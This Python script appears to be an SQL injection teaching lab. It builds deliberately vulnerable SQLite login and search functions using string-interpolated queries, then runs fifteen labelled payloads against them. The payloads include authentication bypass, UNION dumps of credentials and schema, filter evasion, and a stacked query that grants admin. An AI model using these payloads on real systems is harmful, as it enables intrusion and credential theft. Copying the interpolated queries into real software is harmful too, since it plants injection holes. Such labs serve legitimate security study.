import sqlite3 

db = sqlite3.connect("vuln_database.db") 
cur = db.cursor() 

def search_by_username (db: sqlite3.Connection, username):
    """ Searches for user input username and returns user details."""
    # Vulnerable: building SQL with string interpolation 

    try:
      query = f"SELECT id, username, email FROM users WHERE username = '{username}';"
      sql_string=(f"[vulnerable] executing query: {query!s}") 
      cur = db.cursor() 
      cur.execute(query) 
      result = cur.fetchall()
      return sql_string, result
    except sqlite3.Error as e:
      print(f"Error! {e}")

def authenticate(db: sqlite3.Connection, username, password=''):
    """Authenticates user input username and password"""
    # Vulnerable: building SQL with string interpolation 

    try: 
      query = f"SELECT * FROM credentials WHERE username = '{username}' AND password = '{password}';"
      sql_string=(f"[vulnerable] executing query: {query!s}") 
      cur = db.cursor() 
      cur.execute(query) 
      result = bool(cur.fetchall())
      if not result:
          return sql_string, "Authentication Failed! Enter correct username or password."
      else:
          return sql_string, "Authentication Successful! Welcome."
        
    except sqlite3.Error as e:
      print(f"Error! {e}")

def log_payloads(record_list):
  """Records list of payloads, SQL strings and their results"""
  try:
    with open ("payloads.txt" , 'w') as in_file:
       for record in record_list:
           for item in record:
                   in_file.write(str(item)+ "\n")
           in_file.write("\n")

  except FileNotFoundError:
       print("Error: Could not open file.")

    
if __name__ == "__main__":

    """Iterates through discovered payloads"""
    payload_record_list = []
    payload_list= {"**1. Error-Based -- triggers database error exposing database type and version." : "'",
                   "**2. Classic tautology -- returns all rows from users table." : "' OR 'x'='x", 
                   "**3. Classic tautology -- returns a single row when" : "' OR 'x'='x' LIMIT 1--",
                   "**4. Comment-Based -- bypasses password check.": "admin' --", 
                   "**5. UNION-Based -- checks number of columns returned." : "' UNION ALL SELECT 1,2,3--",
                   "**6. UNION-Based -- returns database version." : "' UNION SELECT sqlite_version(), 1, 2;--",
                   "**7. UNION-Based -- returns all username and password data from credentials table." : "' UNION ALL SELECT username, password, null FROM credentials; --", 
                   "**8. UNION-Based -- returns the schema table type, name and sql statment." : "' UNION ALL SELECT type, name, sql FROM sqlite_master WHERE type ='table';--",
                   "**9. UNION-Based -- returns the schema table type, name and sql statment with name between encoded 'a' and 'z'.": " ' UNION ALL SELECT type, name, sql FROM sqlite_master WHERE name BETWEEN char(97) and char(122);--",
                   "**10: UNION-Based -- returns the credentials having passwords used more than twice." : "' UNION ALL SELECT username, password, count(password) FROM credentials GROUP BY password HAVING count(password)>2;--",
                   "**11. UNION-Based -- returns all the user ids in concatenated form." : "' UNION ALL SELECT SUBSTR(GROUP_CONCAT('0'||id), 1) as user, null, null FROM users;--",
                   "**12. Boolean-Based -- used to guess username char by char, returns True if username starts with 'a'" : "' AND SUBSTR((SELECT username FROM users),1,1) = 'a';--",
                   "**13: Comment Obfuscation -- bypass detection to check number of columns returned by split commands with comments." : "'/**/UNION/**/ALL/**/SELECT/**/1/**/,2/**/,3/**//*",
                   "**14: Character Encoding -- encodes 'admin' to bypass detection filters." : "char(97, 100, 109, 105, 110)",
                   "**15: Stacked Query -- excecutes second query to elevate privileges to 'admin'." : "'; UPDATE users SET role = 'admin' WHERE username = 'john';"
                   }
    
    for payload_descr, payload_username in payload_list.items():
        
        search_username = search_by_username(db, payload_username)
        auth= authenticate(db, payload_username)

        if search_username is not None and auth is not None:
          """Extracts search_by_username() results to write."""  
          search_username_sql_string, search_username_results = search_username
          payload_record = [payload_descr, f"**Payload: {payload_username}", search_username_sql_string, f"Result: {search_username_results}"]
          payload_record_list.append(payload_record)

          """Extracts authenticate() results to write."""
          auth_sql_string, auth_results = auth
          payload_record = [payload_descr, f"**Payload: {payload_username}", auth_sql_string, f"Result: {auth_results}"]
          payload_record_list.append(payload_record)
    log_payloads(payload_record_list)

  
   
